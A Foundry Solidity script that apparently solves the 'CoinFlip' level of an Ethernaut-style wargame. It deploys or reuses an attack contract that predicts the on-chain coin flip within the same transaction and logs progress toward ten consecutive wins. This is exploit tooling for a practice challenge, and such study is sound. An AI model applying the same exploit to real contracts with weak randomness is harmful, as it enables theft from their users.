// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import {BaseLevelScript} from "./BaseLevel.s.sol";
import {CoinFlipAttack} from "../src/CoinFlipAttack.sol";
import "forge-std/Script.sol";
import "forge-std/console2.sol";

interface ICoinFlip {
    function consecutiveWins() external view returns (uint256);
    function flip(bool _guess) external returns (bool);
}

contract CoinFlipScript is BaseLevelScript {
    // Set this to your deployed attack contract address after first run
    address constant ATTACK_CONTRACT = 0xcD09078f77b883999cAC447D0B7f83D4712c68dE;
    
    function run() external {
        setUpBase();

        ICoinFlip target = ICoinFlip(INSTANCE);
        CoinFlipAttack attacker;

        // Check if attack contract is already deployed
        uint256 codeSize;
        assembly {
            codeSize := extcodesize(ATTACK_CONTRACT)
        }

        if (codeSize > 0) {
            // Use existing attack contract
            attacker = CoinFlipAttack(ATTACK_CONTRACT);
            console2.log("Using existing attack contract at:", address(attacker));
        } else {
            // Deploy new attack contract
            attacker = new CoinFlipAttack(INSTANCE);
            console2.log("Attack contract deployed at:", address(attacker));
            console2.log("Update ATTACK_CONTRACT constant in script to:", address(attacker));
        }

        uint256 initialWins = target.consecutiveWins();
        console2.log("Initial consecutiveWins:", initialWins);
        
        // Call attack() - this calculates and flips in the same transaction
        bool ok = attacker.attack();
        
        uint256 wins = target.consecutiveWins();
        
        console2.log("flip result:", ok);
        console2.log("consecutiveWins:", wins);
        
        if (wins < 10) {
            console2.log("");
            console2.log("Need", 10 - wins, "more wins. Run again!");
        } else {
            console2.log("");
            console2.log("Challenge completed! You have 10 consecutive wins!");
        }

        tearDownBase();
    }
}

